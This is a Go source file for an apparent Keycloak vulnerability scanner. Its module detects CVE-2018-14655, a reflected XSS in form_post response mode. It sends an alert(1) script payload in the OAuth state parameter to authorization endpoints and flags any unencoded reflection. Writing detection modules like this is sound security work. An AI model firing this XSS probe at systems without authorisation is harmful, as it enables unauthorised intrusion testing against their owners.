package vuln

import (
	"context"
	"net/url"
	"strings"

	"github.com/hakanyavuz/keyclohack/internal/httpclient"
	"github.com/hakanyavuz/keyclohack/internal/model"
	"github.com/hakanyavuz/keyclohack/internal/module"
	"github.com/hakanyavuz/keyclohack/internal/version"
)

// cve201814655 checks the legacy form_post response-mode reflected XSS
// (CVE-2018-14655). Detection is one unauthenticated GET per candidate; it
// only reports when the canary payload appears with executable markup, never
// from a substring alone.
type cve201814655 struct{ module.Base }

var cve201814655Fix = version.MustParse("4.6.0")
var cve201814655Floor = version.MustParse("3.0.0")

func (m *cve201814655) Info() module.Info {
	return module.Info{
		ID:          "core-cve-2018-14655",
		Name:        "CVE-2018-14655: form_post response-mode reflected XSS",
		Description: "Legacy Keycloak releases reflect the OAuth state parameter unescaped when response_mode=form_post, allowing script execution on the login/consent page (CVE-2018-14655).",
		Severity:    model.Medium,
		Category:    "cve",
		CVEs:        []string{"CVE-2018-14655"},
		CVSS:        6.1,
		Tags:        []string{"keycloak", "cve", "cve2018", "xss", "oauth"},
		Remediation: "Upgrade to Keycloak 4.6.0 or later. Apply output encoding to the state parameter in form_post responses and enforce a strict Content-Security-Policy on login pages.",
		References: []string{
			"https://nvd.nist.gov/vuln/detail/CVE-2018-14655",
			"https://bugzilla.redhat.com/show_bug.cgi?id=1629664",
		},
		Source: "native",
	}
}

func (m *cve201814655) Run(ctx context.Context, tc *module.Context) ([]*model.Finding, error) {
	if tc == nil || tc.Target == nil || tc.HTTP == nil {
		return nil, nil
	}
	if v := tc.Target.Version; v != nil {
		if v.GreaterOrEqual(cve201814655Fix) {
			return nil, nil
		}
		if v.Less(cve201814655Floor) {
			return nil, nil
		}
	}
	const payload = `af0ifjsldkj"><script>alert(1)</script><p class="`
	clients := make([]string, 0, 5)
	seen := map[string]bool{}
	for _, id := range []string{"account", "security-admin-console", "account-console", "admin-cli"} {
		if !seen[id] {
			seen[id] = true
			clients = append(clients, id)
		}
	}
	for _, id := range tc.Target.Clients {
		if !seen[id] && len(clients) < 5 {
			seen[id] = true
			clients = append(clients, id)
		}
	}
	realms := tc.Target.RealmsOrPrimary()
	if len(realms) > 2 {
		realms = realms[:2]
	}
	for _, realm := range realms {
		authEP := tc.Target.Endpoint(realm, "authorization")
		if authEP == "" {
			continue
		}
		for _, clientID := range clients {
			q := url.Values{
				"client_id":     {clientID},
				"response_type": {"token"},
				"response_mode": {"form_post"},
				"scope":         {"openid"},
				"nonce":         {"csa3hMlvybERqcieLH"},
				"state":         {payload},
			}
			resp, err := tc.HTTP.Get(ctx, authEP+"?"+q.Encode(),
				httpclient.WithNoCache(),
				httpclient.WithFollowRedirects(true))
			if err != nil || resp == nil || resp.Status != 200 {
				continue
			}
			body := resp.Text()
			lower := strings.ToLower(body)
			if !strings.Contains(lower, "text/html") && resp.ContentType() != "" && !strings.Contains(strings.ToLower(resp.ContentType()), "html") {
				continue
			}
			// Only accept an executable reflection: the payload prefix and the
			// raw script tag must both be present, and the script tag must not
			// be HTML-encoded.
			if !strings.Contains(body, "af0ifjsldkj") {
				continue
			}
			if !strings.Contains(body, "<script>alert(1)</script>") {
				continue
			}
			if strings.Contains(body, "&lt;script&gt;alert(1)&lt;/script&gt;") {
				continue
			}
			f := tc.NewFinding(m.Info())
			f.Realm = realm
			f.Endpoint = authEP
			f.Confidence = model.Firm
			f.Request, f.Response = resp.Evidence()
			f.Evidence = "response_mode=form_post reflected the state payload as executable markup in the login/consent page (client=" + clientID + ")"
			return []*model.Finding{f}, nil
		}
	}
	return nil, nil
}
